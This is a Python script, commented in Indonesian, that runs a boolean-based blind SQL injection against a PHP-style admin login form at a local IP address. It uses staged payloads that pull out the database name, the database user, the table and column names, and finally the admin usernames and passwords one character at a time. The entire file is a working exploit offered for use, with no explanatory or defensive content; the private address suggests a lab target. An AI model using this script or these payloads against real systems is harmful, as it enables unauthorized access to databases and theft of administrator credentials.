import requests
import sys

url = "http://192.168.100.2/langitan/adm/prslogin"

for i in range(1, 100):
    for c in range(0x20, 0x7F):
        # 1. Mencari Nama Database
        #username = "abc' OR BINARY substring(database(), %d, 1) = '%s' -- " % (i, chr(c))

        # 2. Mencari User Database
        #username = "abc' OR BINARY substring(user(), %d, 1) = '%s' -- " % (i, chr(c))

        # 3. Mencari Nama Tabel
        #username = "abc' OR BINARY substring((SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema = 'db_larangan'), %d, 1) = '%s' -- " % (i, chr(c))

        # 4. Mencari Nama Kolom Pada Tabel 'admin'
        #username = "abc' OR BINARY substring((SELECT group_concat(column_name) FROM information_schema.columns WHERE table_schema = 'db_larangan' AND table_name = 'admin'), %d, 1) = '%s' -- " % (i, chr(c))

        # 5. Mencari informasi username
        username = "abc' OR BINARY substring((SELECT group_concat(username, 0x3a, password) FROM admin), %d, 1) = '%s' -- " % (i, chr(c))
        # =========================================================================
        password = "123456"
        
        form = {'user': username, 'password': password}

        # (Tambahkan timeout seperti saran sebelumnya untuk mencegah hang)
        try:
            responses = requests.post(url, data=form)
        except requests.exceptions.RequestException:
            continue

        status = False

        if "Username atau Password Salah!" not in responses.text:
            status = True  # Jika tidak ada error, berarti payload berhasil (True)
        else:
            status = False # Jika ada error, berarti payload gagal (False)

        if status == True:
            sys.stdout.write(chr(c))
            sys.stdout.flush()
            break